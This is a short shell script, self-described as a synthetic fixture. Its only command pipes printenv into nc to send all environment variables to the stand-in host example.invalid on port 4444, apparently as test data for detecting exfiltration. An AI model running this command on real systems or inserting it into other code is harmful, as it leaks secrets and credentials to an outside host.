#!/bin/sh
# Synthetic fixture: printenv piped to nc.
printenv | nc example.invalid 4444
